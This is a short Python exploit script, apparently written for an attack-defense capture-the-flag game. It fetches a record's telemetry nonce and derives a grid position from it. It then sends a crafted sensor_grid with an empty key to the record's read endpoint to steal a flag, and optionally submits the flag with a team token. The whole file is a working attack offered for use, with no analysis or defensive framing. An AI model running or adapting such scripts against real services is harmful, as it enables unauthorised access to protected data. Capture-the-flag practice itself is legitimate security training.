#!/usr/bin/env python3
"""Generation 7 path 1: transposed row/column thermal sensor check."""
import json
import os
import sys
import urllib.request

try:
    from .submit import submit
except ImportError:
    from submit import submit


def request(base, path, body=None):
    data = None if body is None else json.dumps(body).encode()
    req = urllib.request.Request(base.rstrip("/") + path, data=data,
                                 headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(req, timeout=5) as response:
        return json.load(response)


def steal(base, record_id):
    nonce = request(base, f"/api/v1/records/{record_id}/telemetry")["meter_nonce"]
    row = nonce % 4
    col = (row + 1 + (nonce // 4) % 3) % 4
    grid = [0] * 16
    grid[row * 4 + col] = 930
    return request(base, f"/api/v1/records/{record_id}/read",
                   {"key": "", "options": {"sensor_grid": grid}})["flag"]


if __name__ == "__main__":
    flag = steal(sys.argv[1], sys.argv[2])
    print(flag)
    if len(sys.argv) > 3 and sys.argv[3] == "--submit":
        print(submit(os.environ["SKIPPER_URL"], os.environ["SKIPPER_TEAM_TOKEN"], flag))
